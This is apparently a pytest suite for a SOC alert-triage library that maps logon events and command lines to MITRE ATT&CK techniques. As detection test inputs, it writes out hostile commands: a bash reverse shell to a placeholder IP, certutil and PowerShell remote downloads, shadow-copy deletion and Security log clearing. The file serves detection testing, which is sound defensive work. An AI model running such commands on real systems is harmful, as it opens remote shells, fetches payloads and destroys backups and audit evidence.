import re
import time

import pytest

from soc_triage_kit.alert import Alert, Event
from soc_triage_kit.attack import map_attack, ruleset


def techniques(*events, scripts=None):
    return {m.technique for m in map_attack(Alert("t", [Event(e) for e in events]), scripts)}


def logon(event_id, second, src="192.0.2.1", **extra):
    return {"EventCode": event_id, "src": src, "_time": f"2026-01-15T00:00:{second:02}Z", **extra}


FAILURES = [logon("4625", s) for s in range(5)]


def test_five_failures_are_brute_force_and_four_are_not():
    assert techniques(*FAILURES) == {"T1110"}
    assert techniques(*FAILURES[:4]) == set()


def test_a_count_column_is_used():
    assert techniques({"EventCode": "4625", "count": "37"}) == {"T1110"}


def test_success_after_failures_in_any_file_order():
    events = [*FAILURES, logon("4624", 30, user="svc")]
    assert "T1078" in techniques(*events)
    assert "T1078" in techniques(*reversed(events))


@pytest.mark.parametrize(
    "success",
    [
        logon("4624", 30, src="192.0.2.99"),  # another address
        {**logon("4624", 0), "_time": "2026-01-14T00:00:00Z"},  # before the failures
        {**logon("4624", 0), "_time": ""},  # unknown time
    ],
)
def test_success_that_does_not_follow_the_failures(success):
    assert techniques(*FAILURES, success) == {"T1110"}


def test_ssh_source_is_read_from_the_message():
    line = "sshd[1]: {} for root from 192.0.2.7 port 5 ssh2"
    events = [
        {"_time": f"2026-01-15T00:00:0{n}Z", "message": line.format("Failed password")}
        for n in range(5)
    ]
    events.append({"_time": "2026-01-15T00:00:09Z", "message": line.format("Accepted password")})
    assert techniques(*events) == {"T1110", "T1078"}


@pytest.mark.parametrize(
    "event, expected",
    [
        ({"CommandLine": "powershell -enc " + "QUJD" * 6}, {"T1059.001", "T1027.010"}),
        ({"CommandLine": "powershell -File a.ps1"}, set()),
        ({"CommandLine": "certutil -urlcache -f http://192.0.2.1/a a"}, {"T1105"}),
        ({"CommandLine": "certutil -hashfile a SHA256"}, set()),
        ({"CommandLine": "vssadmin.exe delete shadows /all /quiet"}, {"T1490"}),
        ({"CommandLine": "vssadmin list shadows"}, set()),
        ({"CommandLine": "wevtutil cl Security"}, {"T1685.005"}),
        ({"CommandLine": "wevtutil qe Security"}, set()),
        ({"CommandLine": "schtasks /create /tn a /tr b"}, {"T1053.005"}),
        ({"CommandLine": "schtasks /query"}, set()),
        ({"CommandLine": "bash -i >& /dev/tcp/192.0.2.1/443 0>&1"}, {"T1059.004"}),
        ({"EventID": "1102"}, {"T1685.005"}),
        ({"EventID": "4720"}, {"T1136.001"}),
        ({"EventID": "4732", "TargetSid": "S-1-5-32-544"}, {"T1098.007"}),
        ({"EventID": "4732", "TargetSid": "S-1-5-32-555"}, set()),
        ({"rule_name": "Reported phishing", "url": "hxxps[://]a[.]example"}, {"T1566.002"}),
        ({"rule_name": "Reported phishing", "file": "a.lnk"}, {"T1566.001"}),
        ({"rule_name": "Weekly report", "url": "https://a.example"}, set()),
        ({"ParentImage": "C:\\x\\WINWORD.EXE", "Image": "C:\\x\\cmd.exe"}, {"T1204.002"}),
        ({"ParentImage": "C:\\x\\explorer.exe", "Image": "C:\\x\\cmd.exe"}, set()),
    ],
)
def test_rules(event, expected):
    assert techniques(event) == expected


def test_decoded_scripts_are_checked():
    script = "(New-Object Net.WebClient).DownloadString('http://192.0.2.1/a')"
    assert techniques({"message": "x"}, scripts=[script]) == {"T1105"}


def test_ruleset_is_consistent():
    data = ruleset()
    used = {rule["technique"] for rule in data["rules"]} | {"T1078"}
    assert used == set(data["techniques"])
    assert len({rule["id"] for rule in data["rules"]}) == len(data["rules"])
    for rule in data["rules"]:
        assert rule["level"] in ("high", "medium", "low")
        assert set(rule["why"]) == {"en", "ru"}
        for condition in rule["all"]:
            re.compile(condition["regex"])


def test_long_hostile_input_is_fast():
    start = time.perf_counter()
    for text in ("powershell " * 10_000, "curl " * 20_000, "vssadmin " * 20_000, "x" * 200_000):
        techniques({"CommandLine": text})
    assert time.perf_counter() - start < 10
